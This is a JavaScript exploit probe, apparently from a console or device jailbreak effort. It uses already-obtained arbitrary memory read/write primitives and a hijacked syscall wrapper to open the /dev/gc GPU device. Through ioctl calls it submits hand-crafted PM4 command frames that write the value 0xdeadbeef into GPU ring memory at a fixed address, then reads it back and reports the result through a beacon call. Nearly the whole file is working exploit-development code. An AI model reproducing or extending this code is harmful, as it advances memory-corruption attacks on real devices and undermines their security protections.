// probe346 — write to a cold, non-fetched ring page and read it back.
// Theory: the write path works, but (a) writes to ring[0] corrupt the first PM4
// packet and stall the CP, and (b) a TC read of a line already in L2 returns the
// stale value. Here we write to ring+0x1000 (mapped, never fetched, never read):
//   R1 FRAME copy ring+0x1000 -> 0x226e, CLOSE     (before)
//   R2 READ                                        -> cold value (fetch from mem)
//   R3 FRAME WRITE 0xdeadbeef -> ring+0x1000, CLOSE
//   R4 FRAME copy ring+0x1000 -> 0x226e, CLOSE     (after)
//   R5 READ                                        -> 0xdeadbeef means the write works
// 0xf800045000 = ring 0xf800044000 + 0x1000.
const FRAME = 0xc0488131, READ = 0x40108129, CLOSE = 0xc0088133;
const TGT_LO = 0x00045000, TGT_HI = 0x000000f8;
let P = 0, F = 0, C = 0, ro = 0, fd = -1;
let before = 0, after = 0, wr = -2, clw = -2, e = -9;
function zero(F) { for (let i = 0; i < 72; i++) write8(F + i, 0); }
function copyframe(lo, hi) {
  zero(F);
  write32(F + 0x30, 0x80000000); write32(F + 0x34, 0x80000000); write32(F + 0x38, 0xc0011000);
  write32(F + 0x04, 0x80000000);
  write32(F + 0x08, 0xc0044000);
  write32(F + 0x0c, 0x00100002); // TC/L2 -> reg
  write32(F + 0x10, lo);
  write32(F + 0x14, hi);
  write32(F + 0x18, 0x0000226e);
  write32(F + 0x1c, 0x00000000);
}
function writeframe() {
  zero(F);
  write32(F + 0x30, 0xc0021000);
  write32(F + 0x34, 0x80000000);
  write32(F + 0x38, 0x80000000);
  write32(F + 0x3c, 0x00000000);
  write32(F + 0x04, 0xc0033700);
  write32(F + 0x08, 0x00100500); // dst_sel=5 | confirm (engine 0)
  write32(F + 0x0c, TGT_LO);
  write32(F + 0x10, TGT_HI);
  write32(F + 0x14, 0xdeadbeef);
  write32(F + 0x18, 0x00000000);
  write32(F + 0x1c, 0x00000000);
}
function poc_prepare() {
  const s = '/dev/gc'; P = malloc(8);
  for (let i = 0; i < s.length; i++) write8(P + i, s.charCodeAt(i)); write8(P + s.length, 0);
  F = malloc(72); C = malloc(8); ro = malloc(16);
  for (let i = 0; i < 8; i++) write8(C + i, 0);
  globalThis.POC_ROUNDS = 6;
  globalThis.PROBE_OUTPUTS = [{ tag: 'r', addr: ro, length: 16 }];
}
function u64(a) { const b = native_context.stage.backing; return BigInt(stage_view.getUint32(a - b, true)) | (BigInt(stage_view.getUint32(a - b + 4, true)) << 32n); }
function poc_run() {
  const t = native_context.targets, R = globalThis.POC_ROUND;
  const FR = (tag) => ({ rax: 54, address: t.syscall_wrapper, args: [fd, FRAME, F], tag: tag });
  const RD = (tag) => ({ rax: 54, address: t.syscall_wrapper, args: [fd, READ, ro], tag: tag });
  const CL = (tag) => ({ rax: 54, address: t.syscall_wrapper, args: [fd, CLOSE, C], tag: tag });
  if (R === 0) return [{ rax: 5, address: t.syscall_wrapper, args: [P, 2], tag: 'open' }, { address: t.errno_fn, args: [], tag: 'errno' }];
  if (R === 1) { copyframe(TGT_LO, TGT_HI); return [FR('copy0'), CL('close0'), { address: t.errno_fn, args: [], tag: 'errno' }]; }
  if (R === 2) return [RD('read0'), { address: t.errno_fn, args: [], tag: 'errno' }];
  if (R === 3) { writeframe(); return [FR('write'), CL('closeW'), { address: t.errno_fn, args: [], tag: 'errno' }]; }
  if (R === 4) { copyframe(TGT_LO, TGT_HI); return [FR('copy1'), CL('close1'), { address: t.errno_fn, args: [], tag: 'errno' }]; }
  return [RD('read1'), { address: t.errno_fn, args: [], tag: 'errno' }];
}
function poc_done() {
  const v = globalThis.POC_PREV, R = globalThis.POC_ROUND;
  if (R === 0) { fd = v[1] === null ? -1 : Number(BigInt.asIntN(64, v[1])); return false; }
  if (R === 1) return false;
  if (R === 2) { before = Number((u64(ro) >> 8n) & 0xffffffffn); return false; }
  if (R === 3) { wr = v[1] === null ? -2 : Number(BigInt.asIntN(64, v[1])); clw = v[2] === null ? -2 : Number(BigInt.asIntN(64, v[2])); return false; }
  if (R === 4) return false;
  after = Number((u64(ro) >> 8n) & 0xffffffffn);
  try { e = read_uint32(read_memory(Number(BigInt.asIntN(64, v[v.length - 1])), 4, 'e'), 0); } catch (x) { e = -3; }
  return true;
}
function poc_finish() {
  const h = (x) => '0x' + (x >>> 0).toString(16);
  beacon('P346', `fd=${fd}|before=${h(before)}|write=${wr},${clw}|after=${h(after)}|e${e}`);
}
